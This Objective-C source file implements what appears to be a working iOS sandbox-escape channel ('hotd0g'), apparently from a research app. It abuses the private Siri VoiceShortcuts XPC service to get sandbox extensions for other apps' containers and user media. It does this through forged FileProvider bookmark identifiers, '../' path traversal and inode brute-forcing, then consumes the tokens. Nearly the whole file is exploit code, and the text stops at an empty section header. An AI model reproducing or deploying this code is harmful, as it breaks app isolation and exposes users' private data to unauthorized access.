// SPDX-License-Identifier: GPL-3.0-only
//
//  WCHotd0g.m
//  hotd0g 通道实现。见 WCHotd0g.h 的说明。
//

#import "WCHotd0g.h"

#import <objc/runtime.h>
#import <objc/message.h>
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>
#import <unistd.h>
#import <sys/fsgetpath.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <dirent.h>
#import <limits.h>
#import <libkern/OSByteOrder.h>

static void WCHLog(NSString *format, ...) NS_FORMAT_FUNCTION(1, 2);
static void WCHLog(NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *message = [[NSString alloc] initWithFormat:format arguments:arguments];
    va_end(arguments);
    NSLog(@"[hotd0g] %@", message);
    [[NSNotificationCenter defaultCenter] postNotificationName:@"WCLab.sandbox.log"
                                                        object:nil
                                                      userInfo:@{@"message": message}];
}

/// 环境检测可能在后台线程跑，自检/诊断又可能同时点一下：整条通道的全局状态
/// （连接、载体、缓存）都按这把锁串起来，避免两条线程互相把连接拆了。
static NSRecursiveLock *WCHLock(void) {
    static NSRecursiveLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSRecursiveLock new]; });
    return lock;
}

static NSString *const WCHServiceName = @"com.apple.siri.VoiceShortcuts.xpc";
static NSString *const WCHContainersRoot = @"/private/var/mobile/Containers";
static NSString *const WCHMediaRoot = @"/private/var/mobile/Media";

#pragma mark - 书签结构

static uint32_t WCHRead32(NSData *data, NSUInteger offset, BOOL *ok) {
    if (offset + 4 > data.length) { *ok = NO; return 0; }
    uint32_t value = 0;
    [data getBytes:&value range:NSMakeRange(offset, 4)];
    return OSSwapLittleToHostInt32(value);
}

/// 走 TOC 链找 key 对应的记录偏移。
static uint32_t WCHKeyOffset(NSData *bookmark, NSUInteger header, uint32_t key) {
    BOOL ok = YES;
    uint32_t toc = WCHRead32(bookmark, header, &ok);
    for (int chain = 0; toc && ok && chain < 8; chain++) {
        NSUInteger base = header + toc;
        uint32_t count = WCHRead32(bookmark, base + 16, &ok);
        uint32_t next = WCHRead32(bookmark, base + 12, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = base + 20 + i * 12;
            uint32_t found = WCHRead32(bookmark, entry, &ok);
            uint32_t offset = WCHRead32(bookmark, entry + 4, &ok);
            if (!ok) break;
            if (found == key) return offset;
        }
        toc = next;
    }
    return UINT32_MAX;
}

/// key 指向的原始记录内容（FileProvider identifier 就是一串 UTF-8）。
static NSData *WCHRecordFor(NSData *bookmark, uint32_t key) {
    BOOL ok = YES;
    uint32_t header = WCHRead32(bookmark, 12, &ok);
    if (!ok || header < 16 || header > bookmark.length) return nil;
    uint32_t offset = WCHKeyOffset(bookmark, header, key);
    if (offset == UINT32_MAX) return nil;
    NSUInteger base = header + offset;
    uint32_t length = WCHRead32(bookmark, base, &ok);
    if (!ok || base + 8 + length > bookmark.length) return nil;
    return [bookmark subdataWithRange:NSMakeRange(base + 8, length)];
}

static uint32_t WCHAppend(NSMutableData *body, uint32_t type, const void *bytes, uint32_t length) {
    while (body.length % 4) { uint8_t zero = 0; [body appendBytes:&zero length:1]; }
    uint32_t offset = (uint32_t)body.length;
    uint32_t swappedLength = OSSwapHostToLittleInt32(length);
    uint32_t swappedType = OSSwapHostToLittleInt32(type);
    [body appendBytes:&swappedLength length:4];
    [body appendBytes:&swappedType length:4];
    if (length) [body appendBytes:bytes length:length];
    while (body.length % 4) { uint8_t zero = 0; [body appendBytes:&zero length:1]; }
    return offset;
}

static uint32_t WCHEmit(NSData *source, NSUInteger header, uint32_t oldOffset,
                        NSMutableData *body, NSMutableDictionary *memo,
                        uint32_t leafOffset, NSData *replacement,
                        uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    if (oldOffset == leafOffset && replacement) {
        return WCHAppend(body, leafType, replacement.bytes, (uint32_t)replacement.length);
    }
    NSNumber *seen = memo[@(oldOffset)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = header + oldOffset;
    uint32_t length = WCHRead32(source, base, &ok);
    uint32_t type = WCHRead32(source, base + 4, &ok);
    if (!ok || base + 8 + length > source.length) { *bad = YES; return 0; }

    uint32_t fresh;
    if (type == 0x0601) {
        NSMutableArray<NSNumber *> *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= length; i += 4) {
            uint32_t child = WCHRead32(source, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(WCHEmit(source, header, child, body, memo, leafOffset, replacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offsets = [NSMutableData data];
        for (NSNumber *child in children) {
            uint32_t value = OSSwapHostToLittleInt32(child.unsignedIntValue);
            [offsets appendBytes:&value length:4];
        }
        fresh = WCHAppend(body, 0x0601, offsets.bytes, (uint32_t)offsets.length);
    } else {
        fresh = WCHAppend(body, type, (const uint8_t *)source.bytes + base + 8, length);
    }
    memo[@(oldOffset)] = @(fresh);
    return fresh;
}

/// 整段替换（或新增）一个 TOC key，保留 header 与 TOC 链。
static NSData *WCHRewriteKey(NSData *source, uint32_t key, NSData *record, NSString **error) {
    BOOL ok = YES;
    uint32_t header = WCHRead32(source, 12, &ok);
    if (!ok || header < 16 || header > source.length) {
        if (error) *error = @"bad bookmark header";
        return nil;
    }
    uint32_t targetOffset = WCHKeyOffset(source, header, key);

    NSMutableArray<NSNumber *> *tocIdentifiers = [NSMutableArray array];
    NSMutableArray<NSMutableArray<NSArray<NSNumber *> *> *> *tocEntries = [NSMutableArray array];
    uint32_t tocOffset = WCHRead32(source, header, &ok);
    int guard = 0;
    while (tocOffset && ok && guard++ < 8) {
        NSUInteger table = header + tocOffset;
        uint32_t identifier = WCHRead32(source, table + 8, &ok);
        uint32_t next = WCHRead32(source, table + 12, &ok);
        uint32_t count = WCHRead32(source, table + 16, &ok);
        if (!ok || count > 256) {
            if (error) *error = @"bad bookmark TOC";
            return nil;
        }
        NSMutableArray<NSArray<NSNumber *> *> *entries = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = table + 20 + i * 12;
            uint32_t found = WCHRead32(source, entry, &ok);
            uint32_t offset = WCHRead32(source, entry + 4, &ok);
            if (!ok) {
                if (error) *error = @"bad bookmark TOC entry";
                return nil;
            }
            [entries addObject:@[@(found), @(offset)]];
        }
        [tocIdentifiers addObject:@(identifier)];
        [tocEntries addObject:entries];
        tocOffset = next;
    }
    if (!tocIdentifiers.count) {
        if (error) *error = @"bookmark has no TOC";
        return nil;
    }
    if (targetOffset == UINT32_MAX && record) {
        NSMutableArray<NSArray<NSNumber *> *> *primary = tocEntries.firstObject;
        if (primary.count >= 256) {
            if (error) *error = @"primary TOC full";
            return nil;
        }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray<NSMutableArray<NSArray<NSNumber *> *> *> *updatedTables = [NSMutableArray array];
    for (NSMutableArray<NSArray<NSNumber *> *> *entries in tocEntries) {
        NSMutableArray<NSArray<NSNumber *> *> *updated = [NSMutableArray array];
        for (NSArray<NSNumber *> *pair in entries) {
            uint32_t fresh = WCHEmit(source, header, pair[1].unsignedIntValue, body, memo,
                                     record ? targetOffset : UINT32_MAX, record, 0x0101, &bad);
            if (bad) {
                if (error) *error = @"bookmark record walk failed";
                return nil;
            }
            [updated addObject:@[pair[0], @(fresh)]];
        }
        [updatedTables addObject:updated];
    }

    // TOC 表本身也要搬进新 body，next 指针随后回填。
    NSMutableArray<NSNumber *> *tableOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < updatedTables.count; i++) {
        while (body.length % 4) { uint8_t padding = 0; [body appendBytes:&padding length:1]; }
        [tableOffsets addObject:@(body.length)];
        NSArray<NSArray<NSNumber *> *> *entries = updatedTables[i];
        uint32_t count = (uint32_t)entries.count;
        uint32_t size = OSSwapHostToLittleInt32(20 + count * 12 - 8);
        uint32_t magic = OSSwapHostToLittleInt32(0xfffffffe);
        uint32_t identifier = OSSwapHostToLittleInt32(tocIdentifiers[i].unsignedIntValue);
        uint32_t next = 0;
        uint32_t swappedCount = OSSwapHostToLittleInt32(count);
        [body appendBytes:&size length:4];
        [body appendBytes:&magic length:4];
        [body appendBytes:&identifier length:4];
        [body appendBytes:&next length:4];
        [body appendBytes:&swappedCount length:4];
        for (NSArray<NSNumber *> *pair in entries) {
            uint32_t found = OSSwapHostToLittleInt32(pair[0].unsignedIntValue);
            uint32_t offset = OSSwapHostToLittleInt32(pair[1].unsignedIntValue);
            uint32_t tail = 0;
            [body appendBytes:&found length:4];
            [body appendBytes:&offset length:4];
            [body appendBytes:&tail length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tableOffsets.count; i++) {
        uint32_t next = OSSwapHostToLittleInt32(tableOffsets[i + 1].unsignedIntValue);
        [body replaceBytesInRange:NSMakeRange(tableOffsets[i].unsignedIntValue + 12, 4)
                        withBytes:&next length:4];
    }
    uint32_t firstTable = OSSwapHostToLittleInt32(tableOffsets[0].unsignedIntValue);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTable length:4];

    NSMutableData *output = [NSMutableData dataWithBytes:source.bytes length:header];
    [output appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)output.length);
    [output replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return output;
}

#pragma mark - 连接

@protocol WCHVoiceShortcutsClient <NSObject>
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(id wrapper, NSData *bookmark, NSError *error))reply;
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
@end

static NSXPCConnection *WCHConnection;
static id WCHProxy;
static NSInteger WCHConnectionState;   // 0 未连接 1 就绪 2 失败
static NSDate *WCHNextRetry;           // 整条通道失败后的退避
static NSTimeInterval WCHLastCost;     // 上一次授权花了多久，用于诊断
static NSInteger WCHReplyArity;        // 3: (wrapper, bookmark, error) 2: (wrapper, error)
static BOOL WCHConnectionDropped;      // 这一次调用是不是连接被掐断（而不是 daemon 回了错误）
static NSString *WCHControlNote;       // 控制调用的结果，诊断用

/// 一台机器上能用的组合不一定只有一种：27.0.1 用"默认协议 + options 0"就能通，
/// 往后的系统可能在连接期就掐断，所以每个组合都试一遍，成功的那个粘住。
typedef struct {
    BOOL privileged;
    BOOL realProtocol;
    NSInteger arity;   // 0 = 从 daemon 协议里读
} WCHStrategy;

static const WCHStrategy WCHStrategies[] = {
    {NO,  YES, 0},
    {NO,  NO,  3},
    {NO,  NO,  2},
    {YES, YES, 0},
    {YES, NO,  3},
    {YES, NO,  2},
};
static const NSInteger WCHStrategyCount = sizeof(WCHStrategies) / sizeof(WCHStrategies[0]);
static NSInteger WCHStrategyIndex;

static NSInteger WCHProxyArity(Protocol *real, BOOL useReal) {
    if (!useReal || !real) return WCHStrategies[WCHStrategyIndex].arity ?: 3;
    struct objc_method_description description =
        protocol_getMethodDescription(real, NSSelectorFromString(@"resolveBookmarkData:completion:"), YES, YES);
    const char *block = description.types ? strstr(description.types, "@?<") : NULL;
    if (!block) return 3;
    block += 3;
    if (*block == 'v') block++;
    NSInteger objects = 0;
    for (; *block && *block != '>'; block++) if (*block == '@') objects++;
    NSInteger arity = objects - 1;   // 第一个 @ 是块自身，其余是参数
    return (arity == 2 || arity == 3) ? arity : 3;
}

static void WCHDropConnection(NSString *reason) {
    if (WCHConnection) [WCHConnection invalidate];
    WCHConnection = nil;
    WCHProxy = nil;
    WCHConnectionState = 0;
    if (reason) WCHLog(@"%@", reason);
}

static BOOL WCHConnect(void) {
    if (WCHConnectionState == 1 && WCHProxy) return YES;
    // 早先这里对 state == 2 直接返回 NO，等于把一次失败钉死整个进程：
    // 换组合、重试都没机会。改成记一次"这条组合不行"，然后继续往下试。

    static dispatch_once_t loadOnce;
    dispatch_once(&loadOnce, ^{
        dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);
    });

    const WCHStrategy strategy = WCHStrategies[WCHStrategyIndex];
    Protocol *real = objc_getProtocol("VCVoiceShortcutManagerXPCInterface");
    BOOL useReal = strategy.realProtocol && real != NULL;
    NSXPCInterface *interface = useReal ? [NSXPCInterface interfaceWithProtocol:real]
                                        : [NSXPCInterface interfaceWithProtocol:@protocol(WCHVoiceShortcutsClient)];
    NSUInteger options = strategy.privileged ? 0x1000 : 0;
    // -initWithMachServiceName:options: 在 iOS SDK 里被标成不可用，但运行时还在。
    NSXPCConnection *connection = ((id (*)(id, SEL, NSString *, NSUInteger))objc_msgSend)(
        [NSXPCConnection alloc], NSSelectorFromString(@"initWithMachServiceName:options:"), WCHServiceName, options);
    if (!interface || !connection) {
        WCHLog(@"cannot open %@ (interface=%d)", WCHServiceName, interface != nil);
        WCHConnectionState = 2;
        return NO;
    }
    WCHReplyArity = WCHProxyArity(real, useReal);
    connection.remoteObjectInterface = interface;
    connection.interruptionHandler = ^{
        WCHConnectionDropped = YES;
        WCHLog(@"connection interrupted");
        WCHConnection = nil; WCHProxy = nil; WCHConnectionState = 0;
    };
    connection.invalidationHandler = ^{
        WCHLog(@"connection invalidated");
        WCHConnection = nil; WCHProxy = nil; WCHConnectionState = 0;
    };
    [connection resume];
    id proxy = [connection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        WCHConnectionDropped = YES;
        WCHLog(@"xpc error %@ %ld %@", error.domain, (long)error.code, error.localizedDescription);
        WCHConnectionState = 0;
    }];
    if (!proxy) {
        [connection invalidate];
        WCHConnectionState = 2;
        return NO;
    }
    // 连上不等于能用：daemon 起不来或者不认这个调用方时，resume 之后照样"连上"，
    // 只是后面每个调用都没人回。先拿一个只读的控制调用探一下，通了才算这条组合可用
    // ——这比等真正授权超时再猜要准确得多。
    __block BOOL controlReplied = NO;
    __block NSString *controlNote = nil;
    dispatch_semaphore_t controlSemaphore = dispatch_semaphore_create(0);
    @try {
        ((void (*)(id, SEL, id))objc_msgSend)(proxy,
            NSSelectorFromString(@"getVoiceShortcutsWithCompletion:"),
            ^(NSArray *shortcuts, NSError *error) {
                controlReplied = YES;
                if (error) controlNote = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
                else controlNote = [NSString stringWithFormat:@"%lu shortcuts", (unsigned long)shortcuts.count];
                dispatch_semaphore_signal(controlSemaphore);
            });
    } @catch (NSException *exception) {
        controlNote = exception.reason;
        dispatch_semaphore_signal(controlSemaphore);
    }
    if (dispatch_semaphore_wait(controlSemaphore,
            dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2 * NSEC_PER_SEC))) != 0) {
        controlReplied = NO;
        controlNote = @"no reply in 2s";
    }
    WCHControlNote = controlNote ?: @"?";
    if (!controlReplied) {
        WCHLog(@"control call did not reply on strategy %ld (%@), moving on",
               (long)WCHStrategyIndex, controlNote ?: @"?");
        [connection invalidate];
        WCHConnectionState = 0;
        WCHStrategyIndex = (WCHStrategyIndex + 1) % WCHStrategyCount;
        return NO;
    }

    WCHConnection = connection;
    WCHProxy = proxy;
    WCHConnectionState = 1;
    WCHLog(@"connected (strategy=%ld options=0x%lx arity=%ld realInterface=%d control=%@)",
           (long)WCHStrategyIndex, (unsigned long)options, (long)WCHReplyArity, useReal, controlNote ?: @"?");
    return YES;
}

static int64_t WCHConsumeToken(NSData *scope) {
    typedef int64_t (*consume_fn)(const char *);
    static consume_fn consume;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *sandbox = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW);
        consume = sandbox ? (consume_fn)dlsym(sandbox, "sandbox_extension_consume") : NULL;
    });
    if (!consume || !scope.length) return -1;
    NSMutableData *token = [scope mutableCopy];
    uint8_t nul = 0;
    [token appendBytes:&nul length:1];
    return consume((const char *)token.bytes);
}

/// 一次 resolveBookmarkData:request。连接被掐断就换下一个组合重试；daemon 明确
/// 回了错误说明组合没问题，直接返回，不再折腾。
static BOOL WCHResolveWithin(NSData *bookmark, NSString **outURL, NSData **outScope,
                             NSString **outError, NSTimeInterval timeout, NSTimeInterval budget) {
    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:budget];
    // siriactionsd 是按需启动的：它没起来的时候，第一次连接必然 4099/4097。
    // 先把已知能用的组合重试几轮（每轮之间等一下，给 launchd 时间把它拉起来），
    // 再退到其它组合各试一次。
    for (NSInteger round = 0; round < WCHStrategyCount; round++) {
        const NSInteger retries = WCHStrategyIndex == 0 ? 2 : 1;
        for (NSInteger retry = 0; retry < retries; retry++) {
        if (!WCHConnect()) {
            WCHLog(@"connection unavailable (daemon starting?), retry %ld", (long)retry + 1);
            usleep(200 * 1000);
            continue;
        }
        WCHConnectionDropped = NO;
        __block NSString *url = nil;
        __block NSData *scope = nil;
        __block NSString *failure = nil;
        __block BOOL timedOut = NO;
        dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);

        if (WCHReplyArity == 2) {
            void (^reply)(id, NSError *) = ^(id wrapper, NSError *error) {
                if (wrapper) {
                    @try {
                        scope = [wrapper valueForKey:@"scope"];
                        url = [[wrapper valueForKey:@"url"] path];
                    } @catch (NSException *exception) { failure = exception.reason; }
                }
                if (error) {
                    failure = [NSString stringWithFormat:@"%@ %ld %@",
                               error.domain, (long)error.code, error.localizedDescription];
                    if ([error.domain isEqualToString:NSCocoaErrorDomain] &&
                        (error.code == 4097 || error.code == 4099)) WCHConnectionDropped = YES;
                }
                dispatch_semaphore_signal(semaphore);
            };
            @try {
                ((void (*)(id, SEL, id, id))objc_msgSend)(WCHProxy,
                    NSSelectorFromString(@"resolveBookmarkData:completion:"), bookmark, reply);
            } @catch (NSException *exception) {
                failure = exception.reason;
                WCHConnectionDropped = YES;
            }
        } else {
            void (^reply)(id, NSData *, NSError *) = ^(id wrapper, NSData *bookmarkReply, NSError *error) {
                (void)bookmarkReply;
                if (wrapper) {
                    @try {
                        scope = [wrapper valueForKey:@"scope"];
                        url = [[wrapper valueForKey:@"url"] path];
                    } @catch (NSException *exception) { failure = exception.reason; }
                }
                if (error) {
                    failure = [NSString stringWithFormat:@"%@ %ld %@",
                               error.domain, (long)error.code, error.localizedDescription];
                    if ([error.domain isEqualToString:NSCocoaErrorDomain] &&
                        (error.code == 4097 || error.code == 4099)) WCHConnectionDropped = YES;
                }
                dispatch_semaphore_signal(semaphore);
            };
            @try {
                ((void (*)(id, SEL, id, id))objc_msgSend)(WCHProxy,
                    NSSelectorFromString(@"resolveBookmarkData:completion:"), bookmark, reply);
            } @catch (NSException *exception) {
                failure = exception.reason;
                WCHConnectionDropped = YES;
            }
        }

        NSTimeInterval left = [deadline timeIntervalSinceNow];
        if (left <= 0.2) break;
        NSTimeInterval attemptTimeout = MIN(retry == 0 ? timeout : 0.8, left);
        if (dispatch_semaphore_wait(semaphore,
                dispatch_time(DISPATCH_TIME_NOW, (int64_t)(attemptTimeout * NSEC_PER_SEC))) != 0) {
            timedOut = YES;
            failure = [NSString stringWithFormat:@"no reply in %.1fs", timeout];
        }

        if (scope.length) {
            if (outURL) *outURL = url;
            if (outScope) *outScope = scope;
            if (outError) *outError = nil;
            return YES;
        }
        if (WCHConnectionDropped || timedOut) {
            WCHLog(@"strategy %ld attempt %ld failed (%@)", (long)WCHStrategyIndex, (long)retry + 1, failure ?: @"?");
            WCHDropConnection(nil);
            usleep(200 * 1000);
            continue;
        }
        if (outURL) *outURL = url;
        if (outScope) *outScope = nil;
        if (outError) *outError = failure;
        return NO;
        }
        WCHStrategyIndex = (WCHStrategyIndex + 1) % WCHStrategyCount;
    }
    if (outError) *outError = @"every connection strategy was refused";
    return NO;
}

static BOOL WCHResolve(NSData *bookmark, NSString **outURL, NSData **outScope,
                       NSString **outError, NSTimeInterval timeout) {
    return WCHResolveWithin(bookmark, outURL, outScope, outError, timeout, timeout + 1.0);
}

#pragma mark - 载体

static NSDictionary *WCHCarrier;   // @{@"bookmark", @"blob"}
static NSInteger WCHCarrierState;  // 0 未试 1 就绪 2 失败

static NSData *WCHBookmarkFor(NSString *path, NSString **error) {
    NSError *bookmarkError = nil;
    NSData *bookmark = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                             includingResourceValuesForKeys:nil
                                                              relativeToURL:nil error:&bookmarkError];
    if (!bookmark.length && error) {
        *error = [NSString stringWithFormat:@"%@ %ld %@", bookmarkError.domain,
                  (long)bookmarkError.code, bookmarkError.localizedDescription];
    }
    return bookmark;
}

#pragma mark - 一条路径能不能到

BOOL WCHotd0gCanReach(NSString *path) {
    if (!path.length) return NO;
    return [path hasPrefix:@"/private/var/mobile/Library"] ||
           [path hasPrefix:WCHContainersRoot] || [path isEqualToString:WCHMediaRoot] ||
           [path hasPrefix:[WCHMediaRoot stringByAppendingString:@"/"]];
}

/// /var/... 归一化成 /private/var/...，否则 lstat/open 会拿到 ENOENT，
/// 看起来像"没有权限"，其实是路径写错了。
static NSString *WCHNormalized(NSString *path) {
    if (!path.length) return path;
    NSString *standardized = [path stringByStandardizingPath];
    if ([standardized hasPrefix:@"/var/"]) {
        return [@"/private" stringByAppendingString:standardized];
    }
    return standardized;
}

static BOOL WCHTargetOpens(NSString *path) {
    if (!path.length) return NO;
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_DIRECTORY | O_CLOEXEC);
    if (fd < 0 && errno == ENOTDIR) fd = open(path.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    if (fd >= 0) { close(fd); return YES; }
    return NO;
}

/// 只有"拿到 token 并且目标真的能打开"才算成功：daemon 返回一个指向我们自己容器的
/// token 也是 0，但那什么也打不开。
static int64_t WCHFinishGrant(NSData *scope, NSString *path, NSString *resolved,
                              NSString **method, int64_t failCode) {
    int64_t handle = WCHConsumeToken(scope);
    if (handle < 0) {
        if (method) *method = @"token would not consume";
        return -13;
    }
    if (!WCHTargetOpens(path)) {
        int saved = errno;
        WCHotd0gRelease(handle);
        if (method) *method = [NSString stringWithFormat:@"token does not open target (errno=%d %s, resolved=%@)",
                               saved, strerror(saved), resolved ?: @"?"];
        return failCode;
    }
    if (method) *method = @"ok";
    WCHLog(@"granted %@ (handle=%lld, resolved=%@)", path, (long long)handle, resolved ?: @"?");
    return handle;
}

#pragma mark - 路由一：直接解析目标自己的书签

/// 不需要 FileProvider、不需要 App Group：把目标路径做成普通书签丢给 siriactionsd，
/// 它解析完用一个 FPSandboxingURLWrapper 把 URL + scope 还回来。这是上游 PoC 里最基础
/// 的那条路，WCLab 2.0.3 完全没实现——只走伪造 identifier，一旦穿越深度对不上就全断。
/// 要求只有一条：本进程能对目标 lstat（元数据权限，跨容器通常是放行的）。
int64_t WCHotd0gGrantDirect(NSString *path, NSString **method) {
    NSString *target = WCHNormalized(path);
    NSString *failure = nil;
    NSData *bookmark = WCHBookmarkFor(target, &failure);
    if (!bookmark.length) {
        if (method) *method = [NSString stringWithFormat:@"bookmark failed: %@", failure ?: @"?"];
        return -11;
    }
    NSData *scope = nil;
    NSString *url = nil;
    if (!WCHResolve(bookmark, &url, &scope, &failure, 3.0) || !scope.length) {
        if (method) *method = [NSString stringWithFormat:@"resolve failed: %@", failure ?: @"no scope"];
        return -12;
    }
    return WCHFinishGrant(scope, target, url, method, -14);
}

#pragma mark - 路由二：PhotosFileProvider 相对穿越

/// 穿越深度不是常量：PhotosFileProvider 的根目录在 15/17/26 上不一定同一层级。
/// 2.0.3 写死 `../../../../`，深度不对时 daemon 仍然回一个合法 scope，只是指向别处，
/// 于是 open 失败、看起来像"系统不支持"。这里改成先问出 provider 根目录，再按实际
/// 相对路径拼 item；问不出来时依次试 2..6 层，并用"daemon 回解析出来的 URL 是否就是
/// 目标"来判断哪一层对。
static NSString *WCHProviderRoot;      // 缓存：PhotosFileProvider 的根目录
static NSInteger WCHProviderRootState; // 0 未试 1 有 2 没有

static BOOL WCHLoadCarrier(void);
int64_t WCHotd0gGrantDirect(NSString *path, NSString **method);
int64_t WCHotd0gGrantByInode(NSString *path, NSString **method);

static NSData *WCHForgedItem(NSString *item, NSString **error) {
    if (!WCHLoadCarrier()) {
        if (error) *error = @"no provider carrier";
        return nil;
    }
    NSString *identifier = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@",
                            WCHCarrier[@"blob"], @"com.apple.mobileslideshow.PhotosFileProvider", @"", item];
    return WCHRewriteKey(WCHCarrier[@"bookmark"], 0x2070,
                         [identifier dataUsingEncoding:NSUTF8StringEncoding], error);
}

/// 解析一个 item，返回 daemon 给的 URL 和 scope。
static BOOL WCHResolveItem(NSString *item, NSString **outURL, NSData **outScope, NSString **outError) {
    NSString *rewriteError = nil;
    NSData *forged = WCHForgedItem(item, &rewriteError);
    if (!forged) {
        if (outError) *outError = [NSString stringWithFormat:@"rewrite failed: %@", rewriteError ?: @"?"];
        return NO;
    }
    return WCHResolve(forged, outURL, outScope, outError, 3.0);
}

static NSString *WCHPhotosRoot(void) {
    if (WCHProviderRootState == 1) return WCHProviderRoot;
    if (WCHProviderRootState == 2) return nil;
    WCHProviderRootState = 1;
    NSString *url = nil, *failure = nil;
    NSData *scope = nil;
    if (WCHResolveItem(@"", &url, &scope, &failure) && url.length) {
        WCHProviderRoot = WCHNormalized(url);
        if (scope.length) WCHotd0gRelease(WCHConsumeToken(scope));
        WCHLog(@"PhotosFileProvider root = %@", WCHProviderRoot);
        return WCHProviderRoot;
    }
    WCHProviderRootState = 2;
    WCHLog(@"PhotosFileProvider root unknown (%@)", failure ?: @"?");
    return nil;
}

/// root 到 target 需要爬几层 `..`，以及爬完之后拼什么。
static NSString *WCHTraversalItem(NSString *target, NSInteger *outDepth) {
    NSString *root = WCHPhotosRoot();
    if (!root.length) return nil;
    NSArray<NSString *> *rootParts = [root pathComponents];
    NSArray<NSString *> *targetParts = [target pathComponents];
    NSUInteger shared = 0;
    while (shared < rootParts.count && shared < targetParts.count &&
           [rootParts[shared] isEqualToString:targetParts[shared]]) {
        shared++;
    }
    NSInteger climbs = (NSInteger)rootParts.count - (NSInteger)shared;
    if (climbs < 0) return nil;
    NSMutableString *item = [NSMutableString string];
    for (NSInteger i = 0; i < climbs; i++) [item appendString:@"../"];
    NSMutableArray<NSString *> *tail = [NSMutableArray array];
    for (NSUInteger i = shared; i < targetParts.count; i++) {
        if (targetParts[i].length) [tail addObject:targetParts[i]];
    }
    [item appendString:[tail componentsJoinedByString:@"/"]];
    if (outDepth) *outDepth = climbs;
    return item;
}

int64_t WCHotd0gGrantTraversal(NSString *path, NSString **method) {
    NSString *target = WCHNormalized(path);
    NSMutableArray<NSString *> *tried = [NSMutableArray array];
    NSMutableArray<NSString *> *items = [NSMutableArray array];
    NSInteger depth = 0;
    NSString *item = WCHTraversalItem(target, &depth);
    if (item.length) [items addObject:item];
    // 根目录问不出来或者算出来的相对路径不对时，再试一种假设：provider 根就在
    // /private/var/mobile（早期系统上确实如此），item 直接用 mobile 之下的部分。
    NSString *mobile = @"/private/var/mobile";
    if ([target hasPrefix:[mobile stringByAppendingString:@"/"]]) {
        NSString *relative = [target substringFromIndex:mobile.length + 1];
        if (relative.length && ![items containsObject:relative]) [items addObject:relative];
    }
    if (!items.count) {
        if (method) *method = @"no traversal candidate (carrier or provider root unavailable)";
        return -12;
    }

    int64_t last = -12;
    for (NSString *candidate in items) {
        NSString *url = nil, *failure = nil;
        NSData *scope = nil;
        if (!WCHResolveItem(candidate, &url, &scope, &failure) || !scope.length) {
            [tried addObject:[NSString stringWithFormat:@"%@: %@", candidate, failure ?: @"no scope"]];
            last = -12;
            continue;
        }
        int64_t handle = WCHFinishGrant(scope, target, url, method, -14);
        if (handle >= 0) {
            WCHLog(@"traversal item %@ worked (resolved=%@)", candidate, url ?: @"?");
            return handle;
        }
        [tried addObject:[NSString stringWithFormat:@"%@: resolved=%@", candidate, url ?: @"?"]];
        last = handle;
    }
    if (method && tried.count) *method = [tried componentsJoinedByString:@" | "];
    return last;
}

#pragma mark - 路由三：LocalStorage 的 fid=<inode>

/// fsgetpath 能把 inode 反查成真实路径，所以只要拿到目标 inode，就能让 LocalStorage
/// 供应商签一张覆盖它的扩展（`fp:/<blob>/com.apple.FileProvider.LocalStorage//fid=N`）。
static NSMutableDictionary<NSString *, NSNumber *> *WCHInodeCache;
static NSString *WCHInodeSearchFailure;

static int64_t WCHInodeForPath(NSString *path, uint64_t limit) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{ WCHInodeCache = [NSMutableDictionary dictionary]; });
    NSNumber *cached = WCHInodeCache[path];
    if (cached) return cached.longLongValue;
    struct statfs volume;
    if (statfs("/private/var/mobile", &volume) != 0) {
        WCHInodeSearchFailure = @"statfs failed";
        return 0;
    }
    char buffer[PATH_MAX];
    for (uint64_t inode = 1; inode <= limit; inode++) {
        long length = fsgetpath(buffer, sizeof(buffer), &volume.f_fsid, inode);
        if (length <= 0 || length >= (long)sizeof(buffer)) continue;
        buffer[length] = 0;
        if (strcmp(buffer, path.fileSystemRepresentation) != 0) continue;
        WCHInodeCache[path] = @((long long)inode);
        return (int64_t)inode;
    }
    WCHInodeSearchFailure = [NSString stringWithFormat:@"not found in the first %llu inodes", limit];
    return 0;
}

int64_t WCHotd0gGrantByInode(NSString *path, NSString **method) {
    NSString *target = WCHNormalized(path);
    int64_t inode = WCHInodeForPath(target, 200000);
    if (inode <= 0) {
        if (method) *method = [NSString stringWithFormat:@"inode lookup failed (%@)", WCHInodeSearchFailure ?: @"?"];
        return -10;
    }
    return WCHotd0gGrantFID(inode, method);
}

#pragma mark - 载体

